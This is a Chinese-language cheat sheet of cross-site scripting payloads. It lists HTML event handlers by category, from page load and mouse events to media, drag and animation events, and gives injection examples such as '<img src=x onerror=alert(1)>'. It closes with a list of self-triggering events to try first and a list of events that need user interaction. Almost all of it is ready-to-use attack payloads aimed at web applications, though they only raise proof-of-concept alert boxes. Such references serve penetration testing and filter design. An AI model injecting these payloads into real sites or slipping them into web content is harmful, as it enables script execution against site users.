XSS可执行事件字典
==============================

一、页面加载相关
----------------

- ``onload``：元素/页面加载完成
- ``onerror``：资源加载失败
- ``onbeforeprint``：打印对话框打开前
- ``onafterprint``：打印对话框关闭后
- ``onhashchange``：URL片段变化
- ``onpageshow``：页面显示
- ``onpagehide``：页面隐藏

示例::

    <img src=x onerror=alert(1)>
    <img src=valid.jpg onload=alert(1)>
    <body onhashchange=alert(1)>
    <body onpageshow=alert(1)>
    <body onbeforeprint=alert(1)>

二、鼠标交互相关
----------------

- ``onclick``：点击
- ``onmouseover``：鼠标悬停
- ``onmouseout``：鼠标移出
- ``onmousedown``：鼠标按下
- ``onmouseup``：鼠标释放
- ``onauxclick``：中键/辅助按钮点击
- ``oncontextmenu``：右键菜单

示例::

    <button onclick=alert(1)>Click</button>
    <div onmouseover=alert(1)>Hover</div>
    <div onmousedown=alert(1)>Press</div>
    <div oncontextmenu=alert(1)>RightClick</div>

三、聚焦与表单相关
------------------

- ``onfocus``：获得焦点
- ``onblur``：失去焦点
- ``onfocusin``：获得焦点（冒泡）
- ``onfocusout``：失去焦点（冒泡）
- ``onchange``：内容改变
- ``onsubmit``：表单提交
- ``onreset``：表单重置
- ``oninput``：用户输入

示例::

    <input onfocus=alert(1) autofocus>
    <input onfocusin=alert(1)>
    <input onchange=alert(1)>
    <input oninput=alert(1)>
    <form onsubmit=alert(1)><button>Submit</button></form>
    <form onreset=alert(1)><button type=reset>Reset</button></form>

四、键盘交互相关
----------------

- ``onkeydown``：按下任意键
- ``onkeypress``：按下字符键
- ``onkeyup``：释放按键

示例::

    <input onkeydown=alert(1)>
    <input onkeypress=alert(1)>
    <input onkeyup=alert(1)>

五、媒体相关
------------

- ``onplay``：播放
- ``onpause``：暂停
- ``onended``：播放结束
- ``oncanplay``：可以播放
- ``oncanplaythrough``：可以完整播放

示例::

    <video onplay=alert(1) controls><source src=x.mp4></video>
    <video onended=alert(1) controls><source src=x.mp4></video>
    <audio oncanplay=alert(1)><source src=x.mp3></audio>

六、拖拽相关
------------

- ``ondrag``：拖拽
- ``ondrop``：放置
- ``ondragover``：拖拽经过
- ``ondragleave``：拖拽离开

示例::

    <div ondrag=alert(1) draggable=true>Drag</div>
    <div ondragover=alert(1) ondrop=alert(1)>Drop</div>

七、动画与样式相关
------------------

- ``onanimationstart``：动画开始
- ``onanimationend``：动画结束
- ``ontransitionend``：过渡结束

示例::

    <div style="animation:x 1s" onanimationstart=alert(1)>Anim</div>
    <div style="animation:x 1s" onanimationend=alert(1)>Anim</div>
    <div style="transition:all 1s" ontransitionend=alert(1)>Trans</div>

八、其他常用事件
----------------

- ``onmessage``：接收postMessage消息
- ``onpopstate``：历史记录导航
- ``onresize``：页面大小调整
- ``onscroll``：页面滚动

示例::

    <iframe onmessage=alert(1)></iframe>
    <body onpopstate=alert(1)>
    <body onresize=alert(1)>
    <div style="height:2000px" onscroll=alert(1)>Scroll</div>

九、优先尝试的自动触发事件
--------------------------

- ``onerror``
- ``onload``
- ``onfocus + autofocus``
- ``onanimationstart``
- ``onanimationend``
- ``onpageshow``
- ``onhashchange``
- ``onresize``
- ``onscroll``

十、需要用户交互的事件
----------------------

- ``onclick``
- ``onmouseover``
- ``onmouseout``
- ``onmousedown``
- ``onmouseup``
- ``oncontextmenu``
- ``onkeydown``
- ``onkeypress``
- ``onkeyup``
- ``ondrag``
- ``ondrop``